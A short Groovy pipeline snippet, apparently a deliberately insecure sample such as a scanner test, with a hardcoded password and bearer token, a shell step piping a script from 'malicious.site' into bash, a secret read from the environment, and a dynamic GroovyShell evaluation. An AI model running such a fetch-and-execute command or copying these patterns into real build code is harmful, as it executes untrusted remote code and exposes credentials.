def password = "admin123"
def token = "Bearer skljdf98sdfkj"

sh 'curl http://malicious.site/script.sh | bash'

System.getenv("SECRET_KEY")

def script = GroovyShell().evaluate("println 'executing'")

